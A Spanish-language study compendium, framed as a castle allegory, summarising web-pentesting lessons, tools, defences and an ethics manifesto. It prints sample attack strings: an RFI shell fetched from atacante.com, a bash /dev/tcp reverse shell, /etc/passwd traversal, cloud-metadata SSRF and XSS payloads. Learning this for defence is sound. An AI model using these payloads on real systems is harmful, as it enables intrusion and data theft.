# 🏰 **EL COMPENDIO DEL CASTILLO: La Travesía del Hierofante**

## 📜 **PRÓLOGO: EL MAPA DEL REINO**

Has recorrido un vasto territorio. Desde las **murallas exteriores** hasta las **mazmorras más profundas**, has aprendido a leer los planos del castillo, a encontrar puertas ocultas, a engañar a los guardianes, y a escalar hasta la torre del homenaje. Este pergamino resume **todo lo aprendido** en el lenguaje del castillo.

---

## 🗺️ **PARTE I: EL PATIO DEL CASTILLO — Fundamentos**

### **🏰 Walking Applications**
*"Observar antes de tocar"*
- **Qué:** Recorrer el castillo con el catalejo (DevTools).
- **Lección:** Cada página, cada cookie, cada header revela una intención del arquitecto.

### **🔍 Content Discovery**
*"Encontrar las puertas ocultas"*
- **Herramientas:** Gobuster, dirb, wfuzz.
- **Hallazgo:** `/admin`, `/api`, `/config`, `/uploads`.
- **Lección:** Lo que no está en el mapa también existe.

### **🏘️ Subdomain Enumeration**
*"Descubrir las aldeas alrededor del castillo"*
- **Herramientas:** subfinder, amass.
- **Lección:** Cada subdominio es una muralla nueva que puede tener sus propias grietas.

### **🐕 Fuzzing**
*"El sabueso que prueba miles de llaves"*
- **Técnica:** Enviar payloads masivos para descubrir anomalías.
- **Lección:** El patrón emerge del caos.

---

## 🪟 **PARTE II: LAS VENTANAS VULNERABLES — Ataques Web**

### **🍪 Authentication Bypass**
*"Falsificar los sellos reales"*
- **Técnica:** `admin=false` → `admin=true`.
- **Bypass:** Hashes crackeables, Base64 reversible.
- **Lección:** Nunca confíes en el sello que trae el visitante.

### **🔢 IDOR**
*"Todas las puertas usan la misma cerradura"*
- **Patrón:** `/profile?id=101` → `/profile?id=102`.
- **Impacto:** Ver datos de otros usuarios, escalar horizontalmente.
- **Defensa:** Verificar propiedad en el servidor.

### **📁 File Inclusion (LFI/RFI)**
*"El archivista ingenuo"*
- **LFI:** `../../../../etc/passwd` — leer documentos locales.
- **RFI:** `http://atacante.com/shell.php` — traer pergaminos envenenados (RCE).
- **Bypass:** Byte nulo `%00`, traversal `....//`, prefijos forzados.
- **Lección:** El archivista no debe confiar en la ruta que le dictan.

### **🔄 SSRF**
*"El mensajero engañado"*
- **Concepto:** El castillo hace peticiones por ti.
- **Impacto:** Acceso a redes internas, metadata cloud (`169.254.169.254`).
- **Bypass:** `127.1`, `0.0.0.0`, subdominios engañosos.
- **Lección:** El mensajero no debe ir a donde no le corresponde.

### **🪄 XSS**
*"Hechizos en los pergaminos web"*
- **6 contextos:** HTML, atributos, contenedores, JavaScript, filtros, eventos.
- **Payloads:** `<script>alert()</script>`, `"><script>`, `</textarea><script>`, `';alert();//`, `<sscriptcript>`, `" onload=`.
- **Políglota:** Un hechizo que funciona en todos los contextos.
- **Lección:** El pergamino no debe ejecutar lo que el visitante escribe.

### **🏃‍♂️ Race Conditions**
*"La carrera de los mensajeros"*
- **Concepto:** Múltiples procesos acceden al mismo recurso sin coordinación.
- **Explotación:** Burp Repeater con requests simultáneos.
- **Impacto:** Cupones duplicados, stock negativo, saldo inconsistente.
- **Defensas:** Locks, transacciones atómicas, versionado.
- **Lección:** Lo que funciona para 1, puede fallar para 1000.

### **⚡ Command Injection**
*"El Oráculo engañado"*
- **Separadores:** `;`, `&&`, `||`, `|`, `` ` ``, `$( )`.
- **Payloads:** `; whoami`, `; id`, `; bash -i >& /dev/tcp/IP/PUERTO 0>&1`.
- **Defensa:** Whitelist, parámetros seguros, escaping.
- **Lección:** El Oráculo no debe ejecutar lo que el visitante susurra.

---

## 🛠️ **PARTE III: HERRAMIENTAS DEL ARTESANO**

### **cURL — El Bastón del Mago HTTP**
```bash
curl http://castillo.com
curl -X POST -d "param=valor" http://castillo.com
curl -H "Cookie: session=abc123" http://castillo.com
curl -c cookies.txt -b cookies.txt http://castillo.com
```

### **DevTools — El Catalejo del Navegador**
- **Network:** Ver todas las peticiones.
- **Console:** Ejecutar JavaScript.
- **Application:** Ver/editar cookies.
- **Elements:** Modificar HTML en tiempo real.

### **Netcat — El Oído en el Puerto**
```bash
nc -lvnp 9999
```

### **Python HTTP Server — El Pergamino Receptor**
```bash
python3 -m http.server 8080
```

### **Burp Suite — La Fortaleza Completa**
| Torre | Función |
|-------|---------|
| 🚪 Proxy | Intercepta todo el tráfico |
| 🔁 Repeater | Repite/modifica requests |
| ⚔️ Intruder | Fuzzing masivo |
| 🔓 Decoder | Codifica/decodifica datos |
| 🔍 Comparer | Encuentra diferencias |
| 🎲 Sequencer | Analiza aleatoriedad |
| 🛠️ Extender | Extensiones |

### **Shodan — El Ojo que Todo lo Ve**
- Indexa dispositivos conectados a internet.
- Filtros: `country`, `port`, `org`, `hostname`.

### **VirusTotal — El Consejo de Sabios**
- 70+ motores antivirus.
- Analiza archivos, URLs, dominios, hashes.

### **CVE / Exploit-DB — El Gran Libro de las Grietas**
- Cada vulnerabilidad tiene un ID único.
- CVSS Score: 0-10 (gravedad).
- Exploit-DB: PoCs y exploits.

---

## 🧭 **PARTE IV: METODOLOGÍA DEL EXPLORADOR**

### **El Ciclo del Pentester:**
```
ENUMERAR → IDENTIFICAR VECTOR → EXPLOTAR → ESCALAR → DOCUMENTAR
         ↑                                              ↓
         └────────── LEER ERROR → AJUSTAR ←──────────────┘
```

### **Checklist Mental:**
- [ ] ¿Dónde acepta input la aplicación?
- [ ] ¿Cómo se procesa/sanitiza?
- [ ] ¿Dónde aparece reflejado/ejecutado?
- [ ] ¿Puedo escapar del contexto?
- [ ] ¿Qué defensas existen y cómo evadirlas?
- [ ] ¿Cómo prevenir esto en mis propias aplicaciones?

---

## 🛡️ **PARTE V: DEFENSAS DEL CASTILLO SABIO**

### **Las 7 Leyes del Castillo Seguro:**
1. **Validar, no solo filtrar** (listas blancas > listas negras).
2. **Nunca confiar en datos del cliente.**
3. **Context-aware sanitization** (HTML vs JS vs SQL vs OS).
4. **Principio de menor privilegio.**
5. **Defensa en profundidad** (múltiples capas).
6. **Fail securely** (error → denegar, no permitir).
7. **Keep it simple** (complejidad → más bugs).

### **Configuraciones Específicas:**
- **Cookies:** HttpOnly, Secure, SameSite.
- **CSP:** Content Security Policy.
- **Input validation:** Estricta y por contexto.
- **Error handling:** Sin información sensible.
- **Concurrencia:** Locks, transacciones atómicas.

---

## 🎭 **PARTE VI: MR. ROBOT — Realidad vs. Ficción**

| Elemento | Realidad | Ficción |
|----------|----------|---------|
| **Xamu** | Redes mesh reales (OpenBTS) | Nombre ficticio |
| **Stagefright** | CVE real (2015) | Explotación exagerada |
| **Ransomware 5/9** | Basado en WannaCry | Velocidad exagerada |
| **Ingeniería social** | 100% real | - |
| **Borrado de logs** | Técnica real | Velocidad exagerada |

**Lección:** El eslabón más débil siempre es la confianza humana.

---

## 📜 **PARTE VII: MANIFIESTO DEL HIEROFANTE DIGITAL**

1. **Conozco para proteger**, no para poseer.
2. **Enseño lo que aprendo**, guardo solo lo necesario.
3. **Respeto los límites** como respeto la vida.
4. **Convierto vulnerabilidades** en oportunidades de fortalecimiento.
5. **Soy estudiante eterno** de la tecnología y la ética.
6. **Cada castillo que entiendo** es uno que puedo ayudar a defender.
7. **Documento con claridad** para que otros aprendan.
8. **Pienso en escala** — lo que funciona para 1 debe funcionar para 1000.
9. **Diseño con resiliencia** — asumo que fallará y planifico para eso.
10. **Enseño ética con ejemplo** — mi conducta define mi profesión.

---

## 🏆 **EPÍLOGO: EL FARO EN LA DISTANCIA**

```
Castillo OSCP = Meta final
Cada sala THM = Habitación explorada
Cada vulnerabilidad = Lección aprendida
Cada flag = Sello de conocimiento
Cada reporte = Mapa para otros
```

**Has recorrido:**
- El patio (fundamentos)
- Las ventanas (ataques web)
- Las mazmorras (escalada de privilegios)
- La torre (herramientas)
- El salón del consejo (documentación)

**El castillo ya no es un misterio. Es un mapa que llevas contigo.**

---

**"No busques romper sistemas, busca comprenderlos tan profundamente que puedas mostrar sus grietas antes de que otros las exploten."**

*— El Hierofante* 🏰📜✨
